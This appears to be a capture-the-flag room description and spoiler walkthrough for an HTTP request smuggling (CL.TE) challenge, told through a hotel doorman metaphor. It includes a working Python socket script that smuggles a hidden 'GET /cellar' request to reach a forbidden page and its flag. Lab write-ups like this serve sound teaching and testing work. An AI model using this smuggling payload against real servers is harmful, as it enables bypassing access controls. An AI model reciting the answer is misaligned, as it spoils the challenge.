# Two Front Doors

A **web** room (Hard). The Hotel Meridian has a doorman who takes every guest's message and passes it to the house through one speaking tube, one guest after another. The doorman refuses one request: nobody may ask for the cellar.

The doorman and the house do not measure a message the same way.

## How the room works

Classic HTTP request smuggling (CL.TE): the front proxy trusts `Content-Length`, the back server trusts `Transfer-Encoding: chunked`, over one shared keep-alive connection. A request with both headers lets a hidden `GET /cellar` be left in the buffer and served to the next request.

The page shows for both of them which requests they heard and how each one measured the message. The form on the page cannot win: a browser writes the headers itself and never sends two lengths that disagree. It is there to compare an honest message with one written by hand.

## Walkthrough (spoilers)

### The cellar

**What you see.** A doorman (a proxy) passes your messages to the house (the server) through one shared tube. The doorman "reads how long a message is, counts the letters". The house "listens piece by piece, until somebody says there are no more pieces". The one page nobody may ask for is `/cellar`.

**What it tells you.** The two read the length of a request differently: the doorman believes `Content-Length` (a byte count), the house believes `Transfer-Encoding: chunked` (read until a `0` chunk says stop). If one request carries *both* headers, they disagree about where it ends. The bytes the doorman thinks are still part of your message, the house reads as the *start of the next* request, from the next person in line. You can hide a `GET /cellar` in that gap: the doorman never sees it, the house serves it. This is HTTP request smuggling (CL.TE).

**What to do.** This needs raw bytes on the socket, so a script. In Kali:

```bash
python3 - <<'EOF'
import socket
host, port = "<lab host>", <lab port>
hidden = b"0\r\n\r\nGET /cellar HTTP/1.1\r\nHost: x\r\n\r\n"
s = socket.create_connection((host, port))
s.sendall(b"POST / HTTP/1.1\r\nHost: x\r\nContent-Length: %d\r\nTransfer-Encoding: chunked\r\n\r\n%s" % (len(hidden), hidden))
print(s.recv(4096).decode(errors="replace"))
s2 = socket.create_connection((host, port))
s2.sendall(b"GET / HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n")
print(s2.recv(4096).decode(errors="replace"))
EOF
```

The chunked body ends early (`0\r\n\r\n`), then the hidden `GET /cellar` waits in the tube. The next normal request is answered with the cellar page, and the flag is on its shelf.

## Check and build

```powershell
python tools/build.py two-front-doors
python tools/check.py two-front-doors
```
